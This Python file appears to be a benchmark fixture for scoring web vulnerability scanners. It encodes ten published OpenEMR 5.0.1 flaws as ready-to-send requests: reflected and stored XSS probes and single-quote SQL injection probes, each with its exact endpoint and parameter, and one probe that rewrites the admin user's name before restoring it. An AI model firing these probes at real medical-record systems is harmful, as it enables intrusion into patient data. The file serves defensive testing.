#!/usr/bin/env python3
"""OpenEMR 5.0.1's published flaws (patch 6), to score the generic checks on
(see ../generic-checks/published.py)."""
import os
import re
import sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "generic-checks"))
import setup  # noqa: E402
from published import TAG, Flaw, main, quote  # noqa: E402

SQL_ERROR = "Query Error"
REPORT = {"form_get_hl7": "false", "form_refresh": "true", "form_from_date": "2020-01-01", "form_to_date": "2027-01-01"}
XSS = re.escape(TAG)


def stored_name(_, body):
    """The user's last name, stored with its tag, as the list shows it."""
    works = TAG in setup.sql("SELECT lname FROM users WHERE id=1")
    setup.sql("UPDATE users SET lname='Administrator', active=1, authorized=1 WHERE id=1")
    return works


FLAWS = [
    Flaw("CVE-2019-3963", "xss", "/controller.php", "patient_id",
         lambda s: s.get("/controller.php?document&view&doc_id=1&patient_id=" + quote('1">' + TAG)), XSS),
    Flaw("CVE-2019-16862", "xss", "/interface/forms/eye_mag/view.php", "pid",
         lambda s: s.get("/interface/forms/eye_mag/view.php?id=1&pid=" + quote('">' + TAG)), XSS),
    Flaw("CVE-2019-17409", "xss", "/interface/forms/eye_mag/view.php", "id",
         lambda s: s.get("/interface/forms/eye_mag/view.php?pid=1&id=" + quote('">' + TAG)), XSS),
    Flaw("CVE-2018-15147", "sqli", "/interface/forms_admin/forms_admin.php", "id",
         lambda s: s.get("/interface/forms_admin/forms_admin.php?id=1'&method=enable"), SQL_ERROR),
    Flaw("CVE-2020-29140", "sqli", "/interface/reports/immunization_report.php", "form_code",
         lambda s: s.post("/interface/reports/immunization_report.php", {**REPORT, "form_code[]": "1'"}), SQL_ERROR),
    Flaw("CVE-2020-29143", "sqli", "/interface/reports/non_reported.php", "form_code",
         lambda s: s.post("/interface/reports/non_reported.php", {**REPORT, "form_code[]": "1'"}), SQL_ERROR),
    Flaw("CVE-2021-32102", "sqli", "/library/custom_template/ajax_code.php", "multi",
         lambda s: s.post("/library/custom_template/ajax_code.php", {"source": "display_item", "multi": "1'|"}), SQL_ERROR),
    Flaw("CVE-2019-16404", "sqli", "/interface/forms/eye_mag/js/eye_base.php", "providerID",
         lambda s: s.get("/interface/forms/eye_mag/js/eye_base.php?providerID=1'&enc=1&pid=1"), SQL_ERROR),
    Flaw("CVE-2020-29139", "sqli", "/interface/main/finder/patient_select.php", "searchFields",
         lambda s: s.post("/interface/main/finder/patient_select.php", {"findBy": "Filter", "searchFields": "fname'"}), SQL_ERROR),
    # Last: this incomplete form also turns the account off, put right after.
    Flaw("CVE-2021-32103", "xss", "/interface/usergroup/usergroup_admin.php", "lname",
         lambda s: s.post("/interface/usergroup/usergroup_admin.php", {"mode": "update", "id": 1, "lname": "A" + TAG, "fname": "A",
                                                                       "privatemode": "user_admin"}), stored_name),
]


def signed_in():
    s = setup.Session()
    if not s.login():
        sys.exit("couldn't sign in")
    s.get("/interface/patient_file/summary/demographics.php?set_pid=1")
    s.get("/interface/patient_file/encounter/encounter_top.php?set_encounter=1")
    return s


if __name__ == "__main__":
    main(FLAWS, signed_in)
